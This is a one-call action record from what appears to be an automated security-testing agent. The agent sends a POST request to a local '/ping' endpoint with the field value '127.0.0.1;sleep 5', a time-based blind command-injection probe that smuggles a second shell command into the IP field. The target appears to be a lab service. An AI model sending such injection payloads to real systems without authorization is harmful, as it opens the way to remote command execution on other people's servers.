# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~8s, 若响应延迟≥5s则确认时间盲注","directly_call_identifier":"verify_time_based_cmdi_sleep","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"content-type":"application/x-www-form-urlencoded","https":"auto","method":"POST","post-params":"ip_address=127.0.0.1;sleep 5","redirect-times":3,"show-request":"yes","timeout":20,"url":"http://127.0.0.1:32800/ping"},"next_movements":[{"id":"verify_blind_cmdi","op":"doing"}]}
```

